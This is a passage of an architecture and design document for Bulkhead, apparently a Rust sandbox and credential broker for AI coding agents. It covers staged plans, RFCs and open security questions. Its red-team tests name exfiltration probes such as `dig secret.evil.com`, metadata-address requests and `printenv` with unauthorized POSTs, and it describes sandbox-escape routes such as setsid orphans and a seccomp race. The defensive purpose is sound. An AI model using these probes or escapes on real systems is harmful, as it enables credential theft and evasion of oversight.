├── docs/
│   ├── ARCHITECTURE.md         # This document (threat model, build-vs-adopt, invariants)
│   └── rfcs/                   # Per-topic design decisions & spike results
├── crates/
│   ├── bulkhead-core/          # Domain types, SecretString wrappers, Traits (zero I/O)
│   ├── bulkhead-policy/        # Schema parser, rule evaluator, budget state machine (+ Cedar/Rego adapters)
│   ├── bulkhead-broker/        # Proxy + MITM + cred injection (`tokio-rustls` + `rcgen` + `hyper-util`; + `hickory-dns` in Stage 3)
│   ├── bulkhead-watch/         # Supervisor, cgroup/pgid kill switch, hash-chained audit sink (+ OTel)
│   ├── bulkhead-runtime/       # Pluggable adapters (nono, microsandbox, Docker/OpenSandbox, cloud, internal)
│   └── bulkhead-cli/           # Thin UX entrypoint (`run`, `policy`, `audit`, `report`, `compare`, `rollout-readiness`)
├── redteam/                    # Adversarial conformance tests run *inside* the boundary
└── blueprints/                 # Added last, once contracts stabilize
```

### Core Trait Boundaries (Contributor & Agent Extension Seams)
Keep `bulkhead-core` free of concrete network/OS dependencies and define five narrow, single-responsibility traits—each backed by a standalone conformance test suite so contributors and coding agents can add implementations independently:
- `Runtime`: prepares isolation boundary, launches command with proxy/env wiring, exposes handle for atomic termination (`nono` <-> `microsandbox` <-> Docker/`OpenSandbox` <-> internal runner).
- `CredentialProvider`: resolves a named credential slot into a scoped, short-lived `SecretString` or signing capability (env/Keychain <-> Vault <-> AWS STS <-> internal broker).
- `PolicyEngine`: evaluates `(RequestMeta, SessionState) -> Decision` across `enforce` and `audit` (shadow) modes (declarative built-in <-> Cedar <-> Rego).
- `LlmUsageExtractor`: passively inspects streamed JSON/SSE LLM responses to extract `TokenUsage` (`input_tokens`, `output_tokens`, cached tokens, model ID) per provider without buffering full streams (Anthropic <-> OpenAI <-> Gemini <-> internal gateway).
- `AuditSink`: persists immutable `AuditEvent` and session-summary records (hash-chained JSONL <-> OTel <-> SIEM).

### Staged Implementation & Rust Learning Sequence

| Stage | Goal | Existing Crates Used | Rust Concepts Exercised | Verification Milestone |
| :--- | :--- | :--- | :--- | :--- |
| **Stage 0: Contract & Threat Model** | Finalize RFCs, minimal policy schema, and `bulkhead-core` traits/types. | `serde`, `thiserror`, `secrecy`, `zeroize` | Ownership, enums, error handling, Cargo workspaces. | Deterministic policy parser & rule evaluation unit tests. |
| **Stage 1: Supervisor, Audit & Kill Switch** | Spawn untrusted command in process group / cgroup, stream hash-chained out-of-band JSONL audit log, kill entire tree on timeout/trigger. | `nix` (or Linux cgroup v2), `sha2`, `tracing` | `std::process`, Unix signals, channels, file durability. | Red-team test: agent forks child processes; kill switch terminates the process tree in `<200ms` (full detached-child/orphan coverage on Linux cgroup v2 via `cgroup.kill`; macOS native `setsid()` orphan caveat tracked in RFC-003) and `audit verify` passes. |
| **Stage 2: Reverse-Proxy Broker & Call Budgeter** | Local HTTP reverse proxy (`*_BASE_URL`) with placeholder swap, host/method/path rules, L7 call budgets (`max_calls`), and `<1ms` lease revocation. | `tokio`, `hyper` v1 | Async Rust, `Arc`/atomics, streaming HTTP bodies. | Red-team test: `printenv` + unauthorized POST blocked & revoked in `<5ms`; call-cap experiment records exact calls & retries. |
| **Stage 3: Ephemeral MITM TLS + DNS Gate** | Per-session in-memory CA for arbitrary HTTPS tools (`curl`, `git`, `node`, `python3`), HTTP/2 multiplexed revocation, and optional `hickory-dns` allowlist proxy for non-HTTP / Linux `dns+nft` flows. | `tokio-rustls`, `rcgen`, `hyper-util`, `flate2`, `brotli`, `hickory-dns` | TLS interception, HTTP/2 streams, streaming decompression, DNS packet handling. | Red-team test: `dig secret.evil.com`, raw IP `curl`, and `169.254.169.254` all fail and emit audit events; H2 SSE revokes with `0` post-revocation chunks. |
| **Stage 4: Runtime Adapters + Policy Comparison CLI** | Plug in `nono` (local OS) and `microsandbox` / container / internal runners; ship `bulkhead report` / `bulkhead compare` across permission subsets (`audit` vs. `enforce`, tokens, autonomous minutes, calls). | `nono`, `microsandbox`, `opentelemetry` | Trait objects (`dyn Runtime`), async traits, structured reports. | Same conformance suite passes across >=2 runtimes; policy comparison report contrasts agent token/call/autonomy metrics across two permission subsets. |
| **Stage 5: Enterprise Auth, Policy & Blueprints** | Add AWS STS/SigV4, Vault/OIDC providers, Cedar/Rego engine adapters, and extract proven configs into blueprints. | `cedar-policy` / `regorus`, AWS SDK / `hmac` | Protocol signing, CLI polish (`clap`). | End-to-end coding agent workflow running locally and in CI from one policy file. |

---

## 10. Open Engineering Spikes (Planned RFCs)

Before writing production code, focus RFC energy on the critical-path developer, governance, and broker contracts first, while keeping OS/protocol edge-case extensions modular so contributors can build and harden them independently:

### Core v0.1 Critical Path
1. **[RFC-001 — `nono` & `nono-proxy` Evaluation](rfcs/001-nono-evaluation.md) (Accepted):** Audited `nolabs-ai/nono` `v0.83.0` (`e36593a8`) from source and ran 7 empirical macOS probes. Decision: embed `nono` crate with `.block_dns()` + re-exec launcher; build Bulkhead's own thin L7 broker seam instead of embedding `nono-proxy`.
2. **[RFC-004 — Broker Seam, Atomic Revocation, Configurable Budgets & Telemetry](rfcs/004-broker-budget-revocation.md) (Accepted):** Validated Bulkhead's thin `tokio` + `hyper` v1 plaintext HTTP/1.1 reverse-proxy seam composed with `nono` (`.proxy_only(port).block_dns()`) across 5 empirical macOS probes (`3.1 MB` unstripped, `151` distinct normal crates / `+34` above `nono`'s `117` in spike; `195` raw w/ `(*)`), and defined production refinements for policy-configurable multi-dimensional budgets (calls, tokens, autonomous minutes), passive `LlmUsageExtractor` telemetry, `audit` shadow mode, strict `Phase 1 Revoke -> DiskBarrier` ordering, and lock-ordered connection registration.
3. **[RFC-002 — Practical Agent & Tool Compatibility Matrix](rfcs/002-agent-tool-compatibility.md) (Accepted — Phase A & B Complete):** Audited `hudsucker v0.25.0` (**NO-GO**; dual crypto, detached `CONNECT` tasks, CA key reuse, mutating decoder), validated Bulkhead's thin `tokio-rustls` + `rcgen` (`aws_lc_rs`, `AKI`/`SKI`) + `hyper-util` MITM seam (`9.3 MB`, `163` distinct normal crates / `+45` above `nono`'s `118`, `0` post-revocation chunks across `160/160` H1/H2 SSE streams, immediate drop when H2 `active_streams > 1` skipping the `5 ms` flush grace, `>256 KiB` rolling canary abort, passive `gzip`/`br` `LlmUsageExtractor`), and verified `curl`, `git`, `gh`, `agy`, `node` v24, and `python3` across both offline mocks (Phase A) and read-only live GitHub endpoints (Phase B, also confirming Git Smart HTTP v2 requires `POST /*/git-upload-pack` for read-only fetches) under `nono` `.proxy_only(port).block_dns()` with all 4 mandatory negative controls intact. Decided hybrid Pattern A + Pattern B default and deferred `hickory-dns` past v0.1.
4. **[RFC-006 — Developer UX, Policy Governance & Agent Autonomy Telemetry](rfcs/006-ux-policy-governance-telemetry.md) (Proposed — Design Locked):** Specified the minimal declarative TOML policy (`bulkhead.toml` with `#[serde(deny_unknown_fields)]`, fail-closed route/path validation, and dual `policy_digest`/`structural_digest` promotion integrity), multi-dimensional budgets & affine `CallReservation` `5xx` refund semantics, canonical `LlmUsageExtractor` normalization across Anthropic/OpenAI/Gemini/gateways with decompression-bomb safety bounds and passive-only `stream_options.include_usage` default, interactive/headless `TurnActivity` autonomous-minute accounting, and `bulkhead-cli` (`run`, `policy check`/`diff`, `audit verify`, `report`, `compare`, `rollout-readiness`, exit codes `120..=125`). All critical-path v0.1 RFCs are now ready for Stage 0 (`bulkhead-core` + `bulkhead-policy`).

### Modular Hardening & Enterprise Adapter RFCs (Non-Blocking for v0.1; Contributor-Extensible)
5. **[RFC-003 — macOS vs. Linux Isolation & Kill-Switch Asymmetry](rfcs/003-isolation-kill-switch-asymmetry.md) (Accepted):** Measured `nono` (Seatbelt) against `microsandbox` `v0.8.7` (Apple Hypervisor) on macOS: startup p50 `19 ms` vs. `430 ms`, idle RSS `2 MiB` vs. `203 MiB`, and a `setsid()` descendant surviving `kill()` in `20/20` vs. `0/20` runs. Decision: `nono` stays the default; `MicrosandboxRuntime` ships behind the `microsandbox` feature of `bulkhead-runtime`. Specifies, but does not implement, the Linux cgroup v2 `cgroup.kill` and network-namespace / `dns+nft` adapter.
6. **RFC-005 — Non-Bearer Credentials (AWS STS/SigV4 & Git):** Decide between STS vending vs. SigV4 re-signing proxy and Git HTTPS-rewrite vs. filtered SSH agent behind `CredentialProvider`.

---

## 11. Consolidated Open Questions & Verification Tracker

Tracks unresolved design questions, unverified assumptions, and paper-locked refinements carried forward from accepted RFCs so nothing gets lost between spikes and production code.

| ID | Source RFC | Open Question / Unverified Assumption | Risk / Impact if Unresolved | Owner / Target | Status |
| :--- | :---: | :--- | :--- | :---: | :---: |
| **OQ-01** | [RFC-001](rfcs/001-nono-evaluation.md) / [RFC-003](rfcs/003-isolation-kill-switch-asymmetry.md) | **macOS `setsid()` orphan escape hatch (Probe 6):** Decided to do both. `NonoRuntime` keeps the documented caveat (`20/20` `setsid()` descendants survive `kill()`); the opt-in `MicrosandboxRuntime` ends the whole guest (`0/20` survive, and `0/10` when Bulkhead itself is `SIGKILL`ed). | Under `nono`, detached processes can still outlive Phase 2 (Phase 1 revokes proxy/creds). The microVM costs about `0.4 s` startup and `200 MiB` RSS and runs Linux programs only. | RFC-003 | **Resolved** |
| **OQ-02** | [RFC-001](rfcs/001-nono-evaluation.md) / [RFC-003](rfcs/003-isolation-kill-switch-asymmetry.md) | **Linux Landlock / seccomp & `.block_dns()` parity:** The conformance suite covers direct TCP/UDP, DNS, and local resolver sockets (`systemd-resolved`, `nscd`, D-Bus) on Linux CI (Landlock ABI V6 enforced); hosts below ABI V4 (kernel 6.7) are refused. Remaining: `setsid()` descendants survive `kill()`, and the seccomp notifier's address check can be raced to an external host on the session's proxy port. Landlock holds the port, but for TCP Fast Open this was tested only on the CI kernel (`7.0.0-1024-azure`); if an older kernel misses it, the race covers any TCP port. The race no longer reaches host `AF_UNIX` sockets, because a static seccomp filter refuses to create them. RFC-003 specifies `cgroup.kill` and a loopback-only network namespace to close the rest. | Until the Linux adapter exists, orphaned processes after Phase 2, and, for a deliberately racing program, egress to an external host on the session's proxy port (any TCP port if the kernel's Landlock does not cover Fast Open; untested on older kernels). | Stage 4 (Linux adapter) | Open (Parity tested; adapter specified) |
| **OQ-03** | [RFC-001](rfcs/001-nono-evaluation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) | **Minimal Seatbelt read/temp profile for real CLIs:** Verified in RFC-002: baseline system RO + `/dev/null` RW (required by `git`) + sandbox-local `TMPDIR`/`HOME` + scoped tool-dir RO (`~/.nvm/versions/node/<ver>`, `~/.local/bin`) + CLT `PATH`/`DEVELOPER_DIR` for `xcrun` shims. Remaining: `claude`/`codex` once installed, and `agy`'s ephemeral `127.0.0.1:0` `bind()`. | Over-permissive profiles or broken local-RPC agents (`agy`) on macOS `nono`. | RFC-002 (Done) / RFC-003 (`agy` bind) | Resolved (v0.1; `claude`/`codex` & `agy` bind deferred) |
| **OQ-04** | [RFC-001](rfcs/001-nono-evaluation.md) | **`nono` dependency pin & footprint:** Pinned to `v0.83.0` (`e36593a8`), pulling `115` distinct normal crates (`118` incl. `nono` in spikes; `151` raw w/ `(*)`) including unconditional `sigstore-verify` pulling `rustls-webpki [alloc,std]` (zero `aws-lc-sys`/`ring`/`rustls`), MSRV `1.95`. Track upstream releases/feature-gating vs. quarantine strictly in `bulkhead-runtime`. | Build time, binary bloat, and MSRV coupling across workspace crates. | Stage 4 | Open |
| **OQ-05** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) | **TLS MITM + HTTP/2 multiplexed stream revocation & `hudsucker` go/no-go:** Audited `hudsucker v0.25.0` (**NO-GO**). Verified thin `tokio-rustls` + `rcgen` (`aws_lc_rs`, `AKI`/`SKI`) + `hyper-util` seam: `p50 = 0.003–0.008 ms` Phase 1, `0` post-revocation chunks across `160/160` HTTP/1.1 & multiplexed HTTP/2 SSE streams (`9.3 MB`, `163` distinct normal crates / `+45` above `nono`'s `118`, `0` `ring` symbols), and immediate `revoke_now()` when H2 `active_streams > 1` (skipping `5 ms` flush grace when sibling H2 streams exist). | Resolved; carry bounded leaf-cert cache, `CONNECT`/SNI/`:authority` match, H2 `active_streams > 1` immediate drop, and H2 no-`Connection: close` into Stage 3. | RFC-002 | **Resolved** |
| **OQ-06** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) | **Local DNS pre-flight under `.block_dns()`:** Verified `curl`, `git`, `gh`, `node` v24 (`NODE_USE_ENV_PROXY=1`), and `python3` (`urllib`) perform **zero** local `getaddrinfo()` calls before `CONNECT` under `.block_dns()`; `GODEBUG=netdns=go` resolves `localhost` via `/etc/hosts`. Local `hickory-dns` is **not mandatory for v0.1** (defer to Stage 3). | Avoids unnecessary DNS-server complexity in v0.1 while keeping `mDNSResponder` kernel-blocked. | RFC-002 / Stage 3 | **Resolved (Defer `hickory-dns` to Stage 3)** |
| **OQ-07** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) | **Loopback proxy authentication for uncredentialed routes:** Verified `Proxy-Authorization` in `HTTPS_PROXY` works across `curl`, `node` v24, and `python3` `urllib` (preemptive Basic), plus Apple `git` (2-step keep-alive `407` challenge-response) and `gh` (`407` verified). | Broker must keep sockets open on `407` and exempt `407` retries from L7 budgets and tripwires. | RFC-002 | **Resolved** |
| **OQ-08** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) | **Large request-body exfiltration canary (`> 256 KiB`):** Verified `StreamWithRollingAbort` (`256 KiB` buffer + `(max_ph_len - 1)` sliding overlap window) as default (`1 MiB` upload passes; `256 KiB` boundary split blocked pre-upstream `403`/`0` hits; `~384 KiB` split aborted mid-stream with `0` upstream placeholder leaks) with `Reject413` as strict opt-in. | Production Stage 2 must upgrade matcher to Aho-Corasick and bind pre-flight read loop to `stream_token`. | RFC-002 / Stage 2 | **Resolved (Spec Locked)** |
| **OQ-09** | [RFC-004](rfcs/004-broker-budget-revocation.md) | **Session-pooled upstream client + DNS-rebinding pin:** Spike 2/3 dialed a fresh loopback socket per request. Production needs pooled HTTP/1.1 + HTTP/2 upstream sockets pinned to validated IPs (blocking metadata/link-local post-DNS) and bound to `stream_token`. | Per-request TLS handshakes skew `llm_inference_wait_ms`; unpinned dials allow DNS rebinding; uncancelled pools leak sockets on revoke. | Stage 2 / Stage 3 | Open |
| **OQ-10** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) / [RFC-006](rfcs/006-ux-policy-governance-telemetry.md) | **Unimplemented Stage 1–3 production invariants:** Stage-2 `OwnedPermit` pre-flight, strict `Phase 1 Revoke -> DiskBarrier` ordering, per-record `Durability::{PageCache, DiskBarrier}`, writer `EIO -> revoke_now()` (exit `121`) + parent-dir `sync_all()`, `.create_new(true)` + `RawValue` canonical chain hashing, lock-ordered `Mutex<LeaseState>` `register_connection()` + `server_token` select in MITM loops, `PinnedDrop` split `upstream_complete` vs. revocation ordering, `require_placeholder = true`, bounded concurrent `RetryTracker`, and launcher FD sweep `>= 3` + `env_pass` denylist + interactive PTY proxy. | Currently locked in spec only; must be covered by Stage 1–3 conformance tests. | Stage 1 / Stage 2 / Stage 3 | Open (Spec Locked) |
| **OQ-11** | [RFC-004](rfcs/004-broker-budget-revocation.md) / [RFC-002](rfcs/002-agent-tool-compatibility.md) / [RFC-006](rfcs/006-ux-policy-governance-telemetry.md) | **Passive `LlmUsageExtractor` & autonomous-minute accounting:** Transport verified in RFC-002 (`gzip`/`br` zero-client-buffer streaming); canonical normalization (Anthropic/OpenAI Chat & Responses/Gemini, `input_tokens` inclusive of cache subsets), decompression-bomb bounds (`8 MiB` / `100:1` ratio / `512 KiB` SSE line resync), passive-only `inject_openai_stream_usage = false` default, `5xx` budget exclusion, and interactive Turn-Activity State Machine with retroactive zero-human-submit gap reconciliation locked in RFC-006. | Covered by Stage 1–2 conformance fixtures (`MockClock` + golden SSE/bomb corpus). | Stage 1 / Stage 2 | **Resolved (Spec Locked)** |
